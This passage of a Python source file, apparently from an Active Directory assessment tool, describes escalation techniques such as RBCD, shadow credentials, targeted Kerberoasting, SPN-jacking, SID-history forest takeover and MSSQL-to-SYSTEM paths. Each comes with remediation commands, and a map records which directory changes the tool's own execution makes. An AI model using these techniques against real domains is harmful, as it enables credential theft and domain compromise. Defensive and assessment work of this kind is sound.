    "synclapspassword": {
        "short": (
            "{source} can read or replicate the LAPS-managed local administrator "
            "password of {target}, recovering the cleartext local admin credential "
            "from the directory."
        ),
        "long": (
            "The Local Administrator Password Solution (LAPS) stores each domain-"
            "joined computer's randomised local administrator password in a "
            "directory attribute on the computer object: ms-Mcs-AdmPwd for legacy "
            "LAPS, or the msLAPS-Password / msLAPS-EncryptedPassword attributes for "
            "Windows LAPS. Read access to that confidential attribute is meant to be "
            "restricted to a small set of administrators, but a misconfigured ACL "
            "can grant it to a broader principal. When {source_type} {source} can "
            "read (or replicate) the LAPS attribute of {target}, it recovers that "
            "host's current local administrator password in cleartext and can log on "
            "with full local admin rights, from there dumping cached credentials "
            "and pivoting onward. Because the password is stored in the directory, "
            "no code execution on the target is needed: a single over-permissive "
            "read ACE turns directory access into host compromise."
        ),
        "remediation": (
            "Review the read ACL on the LAPS password attribute for the computer object and remove every principal that is not a sanctioned administrator: Find-AdmPwdExtendedRights -Identity <OU> (legacy LAPS) or Find-LapsADExtendedRights -Identity <OU> (Windows LAPS).",
            "Migrate legacy Microsoft LAPS (ms-Mcs-AdmPwd, stored in cleartext in the directory) to Windows LAPS with encrypted password storage (msLAPS-EncryptedPassword) so the attribute is not readable in cleartext even by an over-permissive ACE.",
            "Scope LAPS read delegation per-OU to the specific admin group responsible for those hosts, never to broad groups such as Authenticated Users; re-apply the delegation with Set-AdmPwdReadPasswordPermission / Set-LapsADReadPasswordPermission.",
            "Rotate the exposed local passwords immediately (Reset-AdmPwdPassword / Reset-LapsPassword) and audit Event ID 4662 for reads of the LAPS attribute by unexpected principals.",
        ),
    },
    "kerberoskeylist": {
        "short": (
            "Using a forged RODC golden ticket, {source} issues a Kerberos Key List "
            "request to a writable domain controller and recovers the account's NT "
            "hash for {target} without DCSync."
        ),
        "long": (
            "A compromised Read-Only Domain Controller (or control of a per-RODC "
            "krbtgt account) lets an attacker forge a golden ticket scoped to that "
            "RODC. The Kerberos Key List attack then abuses a legitimate protocol "
            "feature: presenting that ticket, {source_type} {source} sends a Key "
            "List request (a KERB-KEY-LIST-REQ) to a writable domain controller, "
            "which returns the long-term key (the NT hash) of the target account "
            "{target}. This recovers credential material without a directory-"
            "replication (DCSync) request, so it can succeed where the replication "
            "rights are not held, and it works only when AES key material exists for "
            "the per-RODC krbtgt account being abused. The result is an account NT "
            "hash usable for pass-the-hash or offline cracking, and if the target is "
            "a privileged account it is a direct escalation. The prerequisite is "
            "control over an RODC's krbtgt secret and reachability to a writable DC."
        ),
        "remediation": (
            "Harden every RODC's password-replication policy: keep the Allowed list minimal and never permit an RODC to cache Tier-0 account secrets (Get-ADDomainControllerPasswordReplicationPolicy -Identity <RODC> -Allowed / -Denied).",
            "Treat a compromised RODC as compromise of every account whose secret it was allowed to cache: rotate those account passwords and the per-RODC krbtgt account (msDS-KrbTgtLink) after any RODC compromise.",
            "Physically and logically protect RODCs to the standard of the accounts they cache; a branch-office RODC that caches privileged accounts is a Tier-0 exposure.",
            "Monitor writable DCs for Key List requests (Event ID 4769 for the target account paired with an RODC-scoped ticket) and investigate any that do not originate from a legitimate RODC.",
        ),
    },
    "owns": {
        "short": (
            "{source} is the OWNER of {target}, and an object's owner can always "
            "rewrite its DACL, so ownership is implicit full control over {target}."
        ),
        "long": (
            "In Active Directory the owner of an object holds the implicit "
            "WRITE_DAC and READ_CONTROL rights regardless of the object's DACL: an "
            "owner can always read and rewrite the object's own permissions. So when "
            "{source_type} {source} owns {target}, it can grant itself any explicit "
            "right it wants (FullControl / GenericAll) by editing the DACL, and from "
            "there run whatever technique that right enables: resetting a user's "
            "password, configuring RBCD on a computer, adding a key credential for "
            "PKINIT, or, if the target is the domain object, granting itself the "
            "replication rights for DCSync. Ownership is therefore functionally "
            "equivalent to GenericAll, but it is easy to overlook because it is not "
            "listed as an ACE in the DACL: it is the owner field of the security "
            "descriptor. Unexpected ownership of a sensitive object (a privileged "
            "user, a computer, an OU, or the domain head) is a direct control "
            "finding."
        ),
        "remediation": (
            "Read the object's owner and, where it is wrong, reset it to the correct administrative principal: Set-Acl on the AD path after building an owner with $acl.SetOwner([System.Security.Principal.NTAccount]'{netbios_domain}\\Domain Admins'), or dsacls \"{target_dn}\" /takeownership.",
            "Investigate how ownership was acquired: an object created by a low-privileged account is owned by that account by default, and a Creator Owner ACE or a delegated create right on the parent OU is the usual source; correct the delegation so new objects are owned by an administrative group.",
            "For sensitive containers, set the default owner on the parent OU and enable inheritance so newly created objects are owned by the intended administrative group, not by whoever ran the wizard.",
            "Audit ownership of privileged users, computers, OUs, and the domain head periodically, and alert on Event ID 5136 modifications to the owner field of Tier-0 objects.",
        ),
    },
    "allextendedrights": {
        "short": (
            "{source} holds All-Extended-Rights over {target}, a superset of the "
            "control-access rights that includes password reset, LAPS read, and "
            "DCSync: so it can fully control {target}."
        ),
        "long": (
            "Extended rights are the special control-access rights AD defines beyond "
            "ordinary read/write, each identified by a rights-GUID: Reset Password, "
            "the DS-Replication-Get-Changes(-All) rights that make DCSync, the "
            "ms-Mcs-AdmPwd (LAPS) read right, and others. AllExtendedRights grants "
            "the WHOLE set at once. So when {source_type} {source} holds "
            "AllExtendedRights over {target}, it holds every one of those rights "
            "simultaneously: it can reset the target user's password, read the "
            "target computer's LAPS password, or (if the target is the domain "
            "object) perform DCSync. It is one of the most powerful ACEs to find on "
            "a sensitive object because it collapses many distinct escalation "
            "techniques into a single grant, and it is often introduced by an "
            "over-broad delegation (a help-desk delegation applied at too high a "
            "scope, for instance). The concrete follow-on depends on the target's "
            "type, but in every case AllExtendedRights over a privileged object is a "
            "direct path to controlling it."
        ),
        "remediation": (
            "Enumerate the ACEs granting All-Extended-Rights over the object and remove any that is not a required administrator: (Get-Acl \"AD:{target_dn}\").Access | Where-Object { $_.ActiveDirectoryRights -match 'ExtendedRight' -and $_.ObjectType -eq '00000000-0000-0000-0000-000000000000' }.",
            'Revoke the over-broad ACE with dsacls (dsacls "{target_dn}" /R "{source_identity}") and replace it, where a delegation is genuinely needed, with the single specific extended right required (e.g. only Reset Password) rather than the whole set.',
            "Find the delegation source (an AllExtendedRights ACE applied at an OU or the domain root usually comes from a delegation wizard run at too high a scope) and re-scope it to the narrowest OU and the least-privilege right.",
            "Audit Event ID 5136 for ACL changes on Tier-0 objects and alert on any new AllExtendedRights grant to a non-administrative principal.",
        ),
    },
    "writespn": {
        "short": (
            "{source} can write a servicePrincipalName onto {target}, making the "
            "account kerberoastable on demand so its password hash can be requested "
            "and cracked offline."
        ),
        "long": (
            "Write access to the servicePrincipalName attribute of a target account "
            "is a targeted-Kerberoasting primitive. Kerberoasting normally works "
            "only against accounts that already have an SPN; but if {source_type} "
            "{source} can WRITE the SPN attribute of {target}, it can ADD an "
            "arbitrary SPN to that account, then request a service ticket (TGS-REP) "
            "for it. Because the ticket is encrypted with the target account's "
            "password-derived key, the attacker cracks it offline to recover the "
            "password, and afterwards can remove the SPN it added to cover its "
            "tracks. This converts a benign-looking attribute-write ACE into "
            "credential theft against any account whose password is crackable, "
            "including service and even privileged accounts. The write is usually "
            "exposed by an over-broad WriteProperty ACE on the account object. It is "
            "sometimes called 'targeted Kerberoasting' because the attacker chooses "
            "the victim rather than relying on whoever already has an SPN."
        ),
        "remediation": (
            "Enumerate who can write the servicePrincipalName attribute of the account and remove non-administrative principals: (Get-Acl \"AD:{target_dn}\").Access | Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty' -and $_.ObjectType -eq 'f3a64788-5306-11d1-a9c5-0000f80367c1' }.",
            'Revoke the offending ACE with dsacls (dsacls "{target_dn}" /R "{source_identity}") so only intended administrators can modify SPNs, closing the targeted-Kerberoasting avenue.',
            "Enforce strong (25+ character) passwords on any account that could be given an SPN, or migrate service identities to gMSA, so an added SPN yields an uncrackable ticket.",
            "Audit Event ID 5136 for changes to the servicePrincipalName attribute and Event ID 4769 with RC4 encryption for the roast itself, and alert on an SPN added then removed within a short window.",
        ),
    },
    "writeaccountrestrictions": {
        "short": (
            "{source} can write the account-restriction property set of {target}; on "
            "a computer object this includes msDS-AllowedToActOnBehalfOfOtherIdentity, "
            "enabling resource-based constrained delegation."
        ),
        "long": (
            "The Account Restrictions property set groups several account-control "
            "attributes, and write access to it over a COMPUTER object includes "
            "write access to msDS-AllowedToActOnBehalfOfOtherIdentity: the "
            "attribute that configures Resource-Based Constrained Delegation (RBCD). "
            "When {source_type} {source} can write account restrictions on {target}, "
            "it can point that attribute at a computer account it already controls, "
            "which authorises that controlled account to impersonate ANY user to "
            "services on {target} via S4U2Self + S4U2Proxy. The attacker then "
            "requests a service ticket as, for example, a domain administrator to a "
            "service on {target} and gains privileged access to the host. If the "
            "attacker does not already own a computer account, it creates one "
            "(subject to ms-DS-MachineAccountQuota) to use as the delegate. This "
            "turns an attribute-write ACE on a computer into full compromise of that "
            "computer. The abuse needs a controlled account with an SPN as the "
            "delegate; RBCD via an already-owned computer works even when "
            "MachineAccountQuota is exhausted."
        ),
        "remediation": (
            "Enumerate who can write the account-restrictions property set on the computer and remove non-administrative principals: (Get-Acl \"AD:{target_dn}\").Access | Where-Object { $_.ObjectType -eq '4c164200-20c0-11d0-a768-00aa006e0529' }.",
            "Read and, where unexpected, clear the RBCD attribute: Get-ADComputer {target_hostname} -Properties msDS-AllowedToActOnBehalfOfOtherIdentity then Set-ADComputer {target_hostname} -Clear msDS-AllowedToActOnBehalfOfOtherIdentity.",
            "Set ms-DS-MachineAccountQuota to 0 (Set-ADDomain -Identity <domain> -Replace @{'ms-DS-MachineAccountQuota'=0}) so an attacker cannot create a new computer account to use as the delegate. Note this does not stop RBCD via an already-owned computer, so the ACE fix above is the primary control.",
            "Audit Event ID 5136 for changes to msDS-AllowedToActOnBehalfOfOtherIdentity and Event ID 4769 for S4U2Proxy ticket requests, and alert on delegation configured to a non-service computer account.",
        ),
    },
    "writelogonscript": {
        "short": (
            "{source} can set the scriptPath (logon script) of {target} to "
            "attacker-controlled content, so the next time {target} logs on it runs "
            "the attacker's code as that user."
        ),
        "long": (
            "The scriptPath attribute of a user object names a logon script that the "
            "workstation executes, in the user's context, at each interactive logon. "
            "When {source_type} {source} can write scriptPath on {target}, it points "
            "the attribute at a script it controls (placed on the NETLOGON share, "
            "which authenticated users can read, or at a reachable UNC path). The "
            "next time {target} logs on, that script runs with {target}'s privileges, "
            "giving the attacker code execution as the victim without knowing their "
            "password. It is a wait-for-logon primitive: the payload fires on the "
            "user's schedule, not the attacker's, so it is patient rather than "
            "immediate, and it depends on the target actually logging on and on the "
            "attacker being able to write the referenced script content to a path the "
            "workstation will read. The exposure comes from a write ACE on the user "
            "object combined with write access to a logon-script location."
        ),
        "remediation": (
            "List who can write the scriptPath attribute of the user object and remove non-administrative principals: (Get-Acl \"AD:{target_dn}\").Access | Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty' }.",
            'Revoke the offending write ACE with dsacls (dsacls "{target_dn}" /R "{source_identity}") so only administrators can set logon scripts, and prefer Group Policy logon scripts over per-user scriptPath so the attribute is not a per-object write target.',
            "Lock down the logon-script locations: restrict write access to the NETLOGON share (and any UNC path referenced by scriptPath) to administrators, and audit its contents for unexpected files.",
            "Audit Event ID 5136 for changes to the scriptPath attribute and monitor NETLOGON for new/modified script files; alert on a scriptPath set by a non-administrative principal.",
        ),
    },
    "hasshadowcredentials": {
        "short": (
            "{target} already carries a key credential (msDS-KeyCredentialLink), so "
            "an attacker who controls the corresponding private key can PKINIT as "
            "{target} and recover its NT hash without its password."
        ),
        "long": (
            "The msDS-KeyCredentialLink attribute holds public key credentials used "
            "for certificate-based (PKINIT) Kerberos authentication: the mechanism "
            "behind Windows Hello for Business. When an object already has a shadow "
            "credential entry on {target}, whoever controls the matching private key "
            "can authenticate as {target} over PKINIT and, via the U2U / UnPAC-the-"
            "hash technique, recover {target}'s NT hash, all without ever knowing "
            "or resetting the account's password, and without leaving a password-"
            "reset trace. Legitimate WHfB entries are written by a domain controller; "
            "a key credential added by any non-DC principal, or present where WHfB is "
            "not deployed, is the signature of an attacker having planted (or found) "
            "a shadow credential to maintain access as the account. Because it "
            "survives a password change, it is also a persistence primitive: once "
            "the key credential is in place, the account is impersonable until the "
            "attribute is cleaned. The prerequisite for abuse is possession of the "
            "private key matching an entry present on {target}."
        ),
        "remediation": (
            "Enumerate every object carrying a key credential and audit each entry against your Windows Hello for Business rollout: Get-ADObject -LDAPFilter '(msDS-KeyCredentialLink=*)' -Properties msDS-KeyCredentialLink.",
            "Remove unexpected entries, anything set by a non-DC principal or present where WHfB is not deployed: Set-ADObject -Identity <DN> -Clear msDS-KeyCredentialLink; then reset the affected account's password, as the shadow credential was an alternate authentication path.",
            "Restrict who can write msDS-KeyCredentialLink on user and computer objects to the DCs / WHfB provisioning service, and remove any delegated write ACE that a non-DC principal holds on the attribute.",
            "Enable DS-Access auditing on msDS-KeyCredentialLink (Event ID 5136) in the Default Domain Controllers policy and alert on any write originating from a principal that is not a domain controller.",
        ),
    },
    "privilegedgroupcontrol": {
        "short": (
            "{source} is a member of a terminal privileged group that directly "
            "controls {target}, so it holds that control by membership with no "
            "further technique required."
        ),
        "long": (
            "Some group memberships ARE the compromise: no exploitation step "
            "remains once you are in the group. When {source_type} {source} belongs "
            "to a terminal privileged control group (Domain Admins, Enterprise "
            "Admins, BUILTIN\\Administrators, or another group whose rights directly "
            "control {target}), the membership itself grants control: a Domain Admin "
            "can already act against any object in the domain, so there is no "
            "separate attack to run. This edge exists in the graph to make that "
            "control explicit rather than implied: it records that the path has "
            "reached a principal whose group membership already owns the target. The "
            "risk is not a technique to detect but a membership to justify: every "
            "member of such a group is effectively Tier-0-equivalent for the scope "
            "the group controls, so unexpected or nested membership in these groups "
            "is itself the finding. Remediation is membership hygiene, not patching a "
            "protocol."
        ),
        "remediation": (
            "Audit the recursive membership of every terminal privileged group and remove accounts that do not require standing membership: Get-ADGroupMember -Identity 'Domain Admins' -Recursive (repeat for Enterprise Admins, Schema Admins, and BUILTIN\\Administrators).",
            "Eliminate nested groups inside Tier-0 groups so a single lower-tier group cannot silently confer Domain Admin; privileged groups should contain only individually-vetted, dedicated admin accounts.",
            "Adopt just-in-time / time-bound privileged access (Privileged Access Management) so accounts are added to Tier-0 groups only for the duration of a task, keeping the standing membership near-empty.",
            "Protect the groups with the AdminSDHolder / SDProp mechanism and alert on Event ID 4728/4756 (member added to a security-enabled global/universal group) for any Tier-0 group.",
        ),
    },
    "spnjack": {
        "short": (
            "{source} hijacks a delegated SPN: moving the SPN it can delegate to "
            "onto {target}, then abusing constrained delegation with protocol "
            "transition (S4U) to impersonate any user to {target}."
        ),
        "long": (
            "SPN-jacking abuses constrained delegation with protocol transition "
            "(the T2A4D / TrustedToAuthForDelegation flag) together with write "
            "access to service principal names. {source_type} {source} holds "
            "msDS-AllowedToDelegateTo entries plus TrustedToAuthForDelegation, which "
            "lets it request tickets, via S4U2Self then S4U2Proxy, to the specific "
            "services named in its delegation list, and, crucially, it can request "
            "them as ANY user (protocol transition). The 'jack' is that an SPN is "
            "not permanently bound to one host: by moving the SPN that appears in "
            "the delegation list from its legitimate owner onto {target}, the "
            "attacker makes its existing delegation right resolve to {target}. It "
            "then performs S4U to obtain a service ticket to {target} impersonating "
            "a privileged user (e.g. a domain administrator), gaining privileged "
            "access to that host. This chains an attribute manipulation (SPN move) "
            "with a delegation the principal already legitimately holds, so it needs "
            "no password of the victim and no new delegation grant."
        ),
        "remediation": (
            "Enumerate accounts configured for constrained delegation with protocol transition and remove the flag where it is not required: Get-ADObject -LDAPFilter '(&(msDS-AllowedToDelegateTo=*)(userAccountControl:1.2.840.113556.1.4.803:=16777216))', then Set-ADAccountControl -Identity <account> -TrustedToAuthForDelegation $false.",
            "Restrict who can write servicePrincipalName so an attacker cannot move an SPN onto a target: (Get-Acl \"AD:{target_dn}\").Access | Where-Object { $_.ObjectType -eq 'f3a64788-5306-11d1-a9c5-0000f80367c1' }; revoke non-admin write ACEs with dsacls.",
            "Add sensitive accounts to the Protected Users group and set 'Account is sensitive and cannot be delegated' (Set-ADAccountControl -AccountNotDelegated $true) so they can never be impersonated through delegation.",
            "Monitor Event ID 5136 for servicePrincipalName changes and Event ID 4769 for S4U2Proxy ticket requests; a privileged user impersonated to a host by a delegating service account is the SPN-jack signature.",
        ),
    },
    "crossorgtgtdelegation": {
        "short": (
            "{source} escalates across a forest trust by abusing cross-organization "
            "TGT delegation: it captures a forwardable ticket-granting ticket that "
            "crosses the trust boundary and replicates the trusting forest as its DC."
        ),
        "long": (
            "A forest trust configured with cross-organization TGT delegation "
            "(the CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION flag) causes a principal "
            "authenticating from the trusted forest to leave a FORWARDABLE "
            "ticket-granting ticket that can cross the trust boundary. From a "
            "compromised trusted forest, {source} abuses this: it coerces a domain "
            "controller in the TRUSTING forest to authenticate to a service whose "
            "key it holds, captures the forwarded TGT that the coerced "
            "authentication carries, and then uses that ticket to act as the "
            "trusting-forest DC, including replicating its directory (DCSync). The "
            "result collapses the boundary between the two forests: a compromise "
            "confined to one forest becomes control of the other. This is a "
            "high-severity cross-forest escalation because forest trusts are widely "
            "assumed to be a security boundary; TGT delegation across them undoes "
            "that assumption. The prerequisites are control of the trusted forest, "
            "the delegation flag set on the trust, and the ability to coerce a "
            "trusting-forest DC to authenticate back."
        ),
        "remediation": (
            "Audit every forest trust and disable TGT delegation where it is set: Get-ADTrust -Filter * | Select-Object Name, TGTDelegation, then Set-ADTrust -Identity <trust> -TGTDelegation $false so forwardable tickets no longer cross the trust boundary.",
            "Enable SID filtering (quarantine) on the trust unless a specific business need documents otherwise, so injected SIDs from the trusted forest are stripped: netdom trust <trusting> /domain:<trusted> /quarantine:yes.",
            "Add high-value accounts to Protected Users and set 'Account is sensitive and cannot be delegated' so their tickets are never forwardable across the trust.",
            "Monitor DCs for Event IDs 4768/4769 involving another forest's DC account and for replication (Event 4662) requested by a principal authenticating across the trust.",
        ),
    },
    "raisechild": {
        "short": (
            "{source} escalates from a compromised child domain to the forest root "
            "by forging an inter-realm ticket that injects the forest-root "
            "privileged SID history, using the shared forest trust key."
        ),
        "long": (
            "Within a single forest, a child domain and its parent share the "
            "inter-realm trust key, and the forest is a single security boundary: "
            "so a full compromise of a child domain yields the material to take over "
            "the forest root. {source}, having compromised the child domain (holding "
            "its krbtgt key), forges an inter-realm ticket-granting ticket and, "
            "because SID filtering is not applied inside a forest, injects the "
            "forest-root Enterprise Admins SID into the ticket's SID-history field. "
            "Presented to the parent, that ticket is honoured as a member of "
            "Enterprise Admins, granting control of the forest root and thereby the "
            "whole forest. This is the canonical child-to-parent / SID-history "
            "escalation: it is not a misconfiguration to patch but a structural "
            "property of the forest trust model, which is precisely why the forest, "
            "not the domain, is the true security boundary, and why every child "
            "domain must be administered to the same standard as the root. The "
            "prerequisite is full compromise of the child domain (its krbtgt key)."
        ),
        # The child domain is the step's own domain ({domain}), which the scan
        # knows. The account is an administrator of that child domain, which
        # the reader supplies: the generic ``<user>`` slot was filled with the
        # step's source, here the domain object, and printed its DN as a user.
        "remediation": (
            "Administer every child domain to the same Tier-0 standard as the forest root: the forest, not the domain, is the security boundary, so a child-domain compromise is a forest compromise; there is no ACL or trust setting that separates them.",
            "After any suspected child-domain compromise, reset the child domain's krbtgt password twice and treat the forest root as potentially compromised: rotate forest-root Tier-0 credentials and the root krbtgt as well.",
            "Minimise the number of domains in the forest; each additional child domain is an additional path to the root. Consider consolidating to a single domain where the multi-domain model is not required.",
            "Monitor forest-root DCs for Event ID 4768/4769 inter-realm tickets carrying SID history for Enterprise Admins and for replication (Event 4662) originating from a child-domain principal.",
        ),
    },
    "mssql_token_theft_escalation": {
        "short": (
            "Even with SeImpersonatePrivilege removed from the SQL Server process, "
            "{source} escalates to NT AUTHORITY\\SYSTEM on {target} by recovering a "
            "token from a shared logon session."
        ),
        "long": (
            "Once {source} holds sysadmin on the MSSQL instance on {target}, it can "
            "run OS commands as the SQL Server service account. The usual local "
            "escalation to SYSTEM relies on the service account's "
            "SeImpersonatePrivilege (a 'potato' technique), but administrators "
            "sometimes strip that privilege as a hardening measure. This technique "
            "escalates anyway: rather than needing SeImpersonate, it recovers a "
            "privileged token from a logon session shared on the host (the "
            "Forshaw 2020 shared-logon-session token approach) and impersonates it "
            "to reach NT AUTHORITY\\SYSTEM. SYSTEM on the database server means full "
            "control of the host: reading its LSA secrets, dumping cached "
            "credentials, and using its machine account for onward domain actions. "
            "It is a distinct escalation path precisely because it survives the "
            "common 'we removed SeImpersonate from the SQL service' hardening. The "
            "prerequisite is sysadmin (or an equivalent code-exec foothold) on the "
            "SQL Server instance."
        ),
        "remediation": (
            "Run the SQL Server service under a low-privileged Group Managed Service Account, and keep xp_cmdshell disabled (EXEC sp_configure 'xp_cmdshell',0; RECONFIGURE;) so a sysadmin foothold cannot spawn OS commands as the service account in the first place.",
            "Restrict membership of the SQL sysadmin server role to the minimum: audit it (SELECT p.name FROM sys.server_role_members r JOIN sys.server_principals p ON r.member_principal_id = p.principal_id) and remove application/service logins that do not need it.",
            "Because this path survives removing SeImpersonate, also isolate the SQL host: enforce tier separation so no privileged logon session an attacker could steal a token from exists on the database server, and apply the latest OS patches.",
            "Monitor Event IDs 4688 (process creation under the SQL service account), 7045 (service install), and 5145 (share access) on the SQL host, plus SQL error-log entries for xp_cmdshell configuration changes.",
        ),
    },
    "mssql_seimpersonate_escalation": {
        "short": (
            "{source} escalates from MSSQL sysadmin on {target} to NT AUTHORITY\\"
            "SYSTEM by abusing the SQL service account's SeImpersonatePrivilege. Code "
            "loaded into SQL Server's memory obtains a SYSTEM token, which the service "
            "account is then allowed to assume."
        ),
        "long": (
            "The SQL Server service account runs with SeImpersonatePrivilege by "
            "default, which permits impersonating a token handed to it. Once "
            "{source} holds sysadmin on the MSSQL instance on {target}, it can load "
            "a CLR (.NET) assembly directly into SQL Server memory as a hexadecimal "
            "literal (no file is written to disk, which sidesteps write-time AV) "
            "and use it to run a 'potato' coercion (for example RPCSS or DCOM/BITS "
            "local coercion) that yields a SYSTEM token, which SeImpersonate then "
            "lets it assume. The outcome is NT AUTHORITY\\SYSTEM on the database "
            "server: full host control, credential harvesting, and use of the "
            "machine account for domain actions. This is the classic MSSQL-to-SYSTEM "
            "path and depends on the SQL service account still holding "
            "SeImpersonatePrivilege (the token-theft variant covers the case where "
            "it has been removed). The prerequisite is sysadmin on the SQL Server "
            "instance."
        ),
        "remediation": (
            "Close the way in first: keep SQL sysadmin membership to the minimum (audit sys.server_role_members), revoke EXECUTE on xp_cmdshell in the master database from every login that does not administer the server, and remove the xp_cmdshell proxy credential where it is not needed (EXEC sp_xp_cmdshell_proxy_account NULL;).",
            "Keep xp_cmdshell and CLR integration disabled unless explicitly required (EXEC sp_configure 'xp_cmdshell',0; EXEC sp_configure 'clr enabled',0; RECONFIGURE;) so an account that reaches the server cannot spawn operating-system commands or load an in-memory assembly.",
            "Removing SeImpersonatePrivilege from the SQL Server service account does not close this path on its own: the service's stored logon token can still be recovered to reach SYSTEM. Run the service under a low-privileged Group Managed Service Account with an isolated logon session, and keep the database host fully patched so the local coercion primitives are closed.",
            "Monitor Event IDs 4688 (process creation under the SQL service account) and 7045, and SQL error-log entries for CLR/xp_cmdshell configuration changes, which indicate the escalation being staged.",
        ),
    },
    "mssql_trustworthy_db_escalation": {
        "short": (
            "A TRUSTWORTHY database owned by a sysadmin on {target} lets {source} "
            "with db_owner rights impersonate dbo and gain effective SQL sysadmin "
            "through EXECUTE AS."
        ),
        "long": (
            "When a database's TRUSTWORTHY property is ON and the database is owned "
            "by a login that is a member of the sysadmin server role, the security "
            "boundary between the database and the instance collapses. {source}, "
            "holding db_owner rights in that database (or able to run EXECUTE AS "
            "USER = 'dbo'), can impersonate the dbo user; because dbo maps to the "
            "sysadmin-owning login and TRUSTWORTHY lets the impersonation context "
            "cross into the server scope, the impersonated context has effective "
            "sysadmin over the whole instance. From effective sysadmin, {source} can "
            "add itself to the sysadmin role, enable xp_cmdshell, and run OS commands "
            "on {target}. The escalation is confirmed in practice with "
            "IS_SRVROLEMEMBER('sysadmin') returning 1 inside the impersonation "
            "context. It is a configuration flaw (TRUSTWORTHY + sysadmin owner), not "
            "a protocol bug: the fix is to remove one of the two conditions. The "
            "prerequisite is db_owner (or equivalent) in a database that meets both "
            "conditions."
        ),
        "remediation": (
            "Turn off TRUSTWORTHY on every database that does not strictly require it (ALTER DATABASE <db> SET TRUSTWORTHY OFF;): this alone breaks the escalation, and most databases never need it.",
            "Where TRUSTWORTHY is genuinely required, change the database owner to a low-privileged login that is NOT a member of the sysadmin role (ALTER AUTHORIZATION ON DATABASE::<db> TO <low_priv_login>;) so impersonating dbo confers no server-level rights.",
            "Audit the two conditions together across the instance: SELECT d.name, d.is_trustworthy_on, sp.name FROM sys.databases d JOIN sys.server_principals sp ON d.owner_sid = sp.sid WHERE d.is_trustworthy_on = 1; and remediate every row.",
            "Keep xp_cmdshell disabled and minimise db_owner grants; monitor SQL error-log and Extended Events for ALTER SERVER ROLE / sp_addsrvrolemember calls that would signal the escalation being used.",
        ),
    },
    "sqladmin": {
        "short": (
            "{source} holds sysadmin over the MSSQL instance on {target}, giving it "
            "full control of the database server and, via xp_cmdshell, OS command "
            "execution on the host."
        ),
        "long": (
            "SQL Server sysadmin is total control of the database instance: read and "
            "write every database, reconfigure the server, and (decisively for "
            "domain compromise) enable and run xp_cmdshell, which executes OS "
            "commands on {target} in the context of the SQL Server service account. "
            "When {source_type} {source} is a sysadmin on the instance (directly, "
            "through a Windows group mapped to a sysadmin login, or via a linked-"
            "server chain), it can turn database control into host code execution and "
            "from there escalate to SYSTEM. Sysadmin is often granted too broadly "
            "(an application account, a Windows group, or BUILTIN\\Administrators "
            "mapped in), so this access frequently exists without anyone intending a "
            "domain-reachable admin to hold it. The follow-on escalations "
            "(SeImpersonate potato, token theft, TRUSTWORTHY-db abuse) all start from "
            "this foothold. The prerequisite is a sysadmin login on the SQL Server "
            "instance."
        ),
        "remediation": (
            "Audit the SQL sysadmin server role and remove every principal that does not require it, especially application logins, Windows groups, and any BUILTIN\\Administrators mapping: SELECT p.name FROM sys.server_role_members r JOIN sys.server_principals p ON r.member_principal_id = p.principal_id WHERE r.role_principal_id = SUSER_ID('sysadmin');.",
            "Keep xp_cmdshell disabled (EXEC sp_configure 'xp_cmdshell',0; RECONFIGURE;) so a sysadmin foothold cannot execute OS commands, and grant applications the least database role they need rather than sysadmin.",
            "Run the SQL Server service under a low-privileged gMSA and enforce tier separation on the database host so that even OS execution as the service account does not reach privileged credentials.",
            "Monitor SQL logins to the sysadmin role and Event ID 4688 on the host for xp_cmdshell child processes; alert on sp_addsrvrolemember calls adding a login to sysadmin.",
        ),
    },
    # END Tier-2 didactic overlays.
}


# ── Environment-change declarations (the safeguard-matrix impact data) ───────
# For each technique, the ledger change ``kind`` tokens its execution path
# registers. See the ``environment_change_kinds`` field docstring for the
# contract; an empty tuple DECLARES "modifies nothing", and a relation absent
# from this map stays UNDECLARED (``None``) and fails loudly downstream.
#
# AUTHORING RULE: add an entry ONLY after reading the technique's execution path
# and the ``register_change`` call it makes. This map describes what ADSCAN
# writes, never what the technique does in the wild.
#
# Deliberately NO file:line provenance here. A hand-copied line number is stale
# after the first refactor and nobody notices, which is the silent failure this
# whole axis exists to prevent. What IS checked, structurally and without
# rotting, is that every kind declared here is a real ledger change kind
# (``cleanup_taxonomy.KIND_DISPLAY``) — so renaming a kind in the ledger fails
# CI here instead of printing a stale claim in a client document. The code
# reference belongs in the commit that adds the declaration, not in the data.
_ENVIRONMENT_CHANGE_DECLARATIONS: dict[str, tuple[str, ...]] = {
    # ── ACL / ACE family. Every branch of ``execute_ace_step`` is explicit, so
    # this family is declared completely, writes and read-only branches alike.
    # The user/computer branch may first ENABLE a disabled target or RESTORE a
    # deleted one (each behind the opt-in consent gate and recorded by
    # ``services/account_lifecycle_ledger.py``); a computer target is taken
    # over through shadow credentials or RBCD, the latter creating a machine
    # account and writing the delegation (``cli/delegations.py``). A user target
    # in a domain without AD CS falls back to a targeted Kerberoast (a temporary
    # SPN, removed at exit) or, for GenericAll only, a password reset; an OU
    # target is granted a FullControl ACE. Each is recorded by its write seam in
    # ``cli/exploits.py`` (``services/directory_write_ledger.py``).
    "genericall": (
        "shadow_credentials_added",
        "spn_added",
        "password_changed",
        "dacl_ace_added",
        "account_enabled",
        "object_restored",
        "machine_account_created",
        "rbcd_delegation_added",
    ),
    "genericwrite": (
        "shadow_credentials_added",
        "spn_added",
        "account_enabled",
        "object_restored",
        "machine_account_created",
        "rbcd_delegation_added",
    ),
    "writeaccountrestrictions": (
        "shadow_credentials_added",
        "account_enabled",
        "object_restored",
        "machine_account_created",
        "rbcd_delegation_added",
    ),
    "addkeycredentiallink": ("shadow_credentials_added",),
    "forcechangepassword": ("password_changed",),
    # AllExtendedRights is pure DISPATCH: execute_ace_step remaps it to the one
    # concrete extended-right abuse the target's object class confers, then
    # falls through to that branch. So its writes are exactly the union of the
    # branches it can reach: a user target reaches the ForceChangePassword
    # branch, which registers ``password_changed`` after the reset confirms; a
    # domain target reaches DCSync and a computer target ReadLAPSPassword, both
    # of which return without registering anything; any other object class is
    # refused before acting.
    "allextendedrights": ("password_changed",),
    "writedacl": ("dacl_ace_added",),
    "writeowner": ("owner_changed",),
    "writespn": ("spn_added",),
    "addmember": ("group_membership_added",),
    "addself": ("group_membership_added",),
    # Ownership grants itself a FullControl ACE first, then chains to the
    # GenericAll actions.
    "owns": (
        "dacl_ace_added",
        "shadow_credentials_added",
        "account_enabled",
        "machine_account_created",
        "rbcd_delegation_added",
    ),
    # Read-only branches: they return without reaching a directory write seam.
    "dcsync": (),
    "readgmsapassword": (),
